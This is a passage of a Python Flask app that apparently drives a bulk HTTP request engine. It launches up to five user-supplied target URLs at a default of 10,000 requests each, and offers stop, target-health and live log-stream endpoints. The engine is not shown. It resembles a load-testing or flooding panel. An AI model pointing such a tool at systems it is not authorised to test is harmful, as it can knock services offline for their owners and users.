        targets = json.loads(raw)
    except Exception:
        targets = []
    if isinstance(targets, str):
        targets = [targets]
    targets = [t.strip() for t in targets if t.strip()][:5]
    if not targets:
        return {"ok": False, "msg": "no valid target"}
    targets = [t if t.startswith(("http://", "https://")) else "http://" + t for t in targets]
    
    reqs = int(request.form.get("requests", 10000))
    
    threading.Thread(target=run_engine, args=(targets, reqs), daemon=True).start()
    return {"ok": True}


@app.route("/stop", methods=["POST"])
def stop():
    stop_event.set()
    task = loop_holder.get("task")
    loop = loop_holder.get("loop")
    if task and loop:
        try:
            loop.call_soon_threadsafe(task.cancel)
        except Exception:
            pass
    log_generation["id"] += 1
    while not log_queue.empty():
        try:
            log_queue.get_nowait()
        except queue.Empty:
            break
    return {"ok": True}


@app.route("/health", methods=["POST"])
def health():
    target = request.form.get("target", "").strip()
    if not target:
        return {"ok": False, "status": "NO TARGET", "ms": 0}
    if not target.startswith(("http://", "https://")):
        target = "http://" + target
    return check_health(target)


@app.route("/stream")
def stream():
    def gen():
        while True:
            time.sleep(0.3)
            payload = {
                "running": state["running"],
                "gen": log_generation["id"],
                "logs": []
            }
            for _ in range(200):
                try:
                    raw = log_queue.get_nowait()
                    payload["logs"].append(json.loads(raw))
                except queue.Empty:
                    break
            
            yield f"data: {json.dumps(payload)}\n\n"
            time.sleep(0.1)
    return Response(gen(), mimetype="text/event-stream")


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8000))
    app.run(host="0.0.0.0", port=port, threaded=True)